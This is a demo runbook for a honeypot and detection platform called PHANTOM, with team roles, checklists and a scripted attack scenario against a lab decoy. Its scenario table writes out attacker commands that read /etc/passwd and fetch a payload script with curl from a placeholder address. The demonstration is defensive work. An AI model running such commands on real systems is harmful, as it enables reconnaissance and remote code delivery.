# Demo runbook

**Architecture:** [§16](../PHANTOM_Complete_Architecture.md#16-demo-scenario) · **Spoken script:** [pitch-script.md](../pitch-script.md)

## Roles

| Role | Person |
|---|---|
| Laptop driver (PHANTOM UI) | Amirtha |
| Attacker terminal | Kesivarshni |
| Speakers | As in the pitch script |
| Backup: restart services, watch logs | Dharshan |

## Day before

- [ ] Full dress rehearsal on the demo hardware, timed against the pitch script.
- [ ] All [isolation tests](testing.md#isolation-tests) pass and are recorded.
- [ ] Benchmark results filled in ([benchmark plan](../pitch-script.md#benchmark-plan)).
- [ ] Cut pitch sections for any component that isn't working.
- [ ] Record a fallback screen capture of a full run. Label it "Recorded run" on screen if it is ever used.

## 30 minutes before

- [ ] Reset the lab to its baseline.
- [ ] Start services in the [deployment order](deployment.md#startup-order); honeypot last.
- [ ] Every sensor shows healthy on the operations dashboard.
- [ ] Attacker terminal open on the simulator, logged out of the decoy.
- [ ] Browser zoom set so the back of the room can read the UI.

## Scenario

| Step | Attacker terminal | PHANTOM shows |
|---:|---|---|
| 1 | `ssh deploy@<decoy addr> -p 2222` | Login in the timeline; Suricata and Zeek records for the connection |
| 2 | `whoami`, `id`, `cat /etc/passwd \| head` | Commands as observed events; BlackSpider detection (inferred) and tactic prediction (predicted, dashed) |
| 3 | `curl -m 5 http://198.51.100.7/payload.sh` | Network attempt, firewall block, and Suricata/Zeek records linked in the graph with method and confidence |
| 4 | — | MISP enrichment for `198.51.100.7`, labeled as context |
| 5 | — | Risk panel and confidence, shown separately with contributing rules |
| 6 | — | Policy triggers (`isolate-host` or `expose-decoy`); action verified by read-back and osquery; telemetry still flowing |
| 7 | — | Audit record for the action |
| 8 | — | (If built) "Open in Arkime" for the flow |

`198.51.100.7` is a documentation address; the request is blocked anyway, so no real traffic leaves the lab.

## If something fails on stage

- **A sensor is down:** say so, show its health status, and continue. Honest degraded evidence is part of the design.
- **The pipeline stalls:** switch to the recorded run, labeled as recorded.
- **Never** present seeded or replayed data as live.

## After the demo

- [ ] Stop the honeypot first.
- [ ] Export the investigation report if needed.
- [ ] Reset the lab.
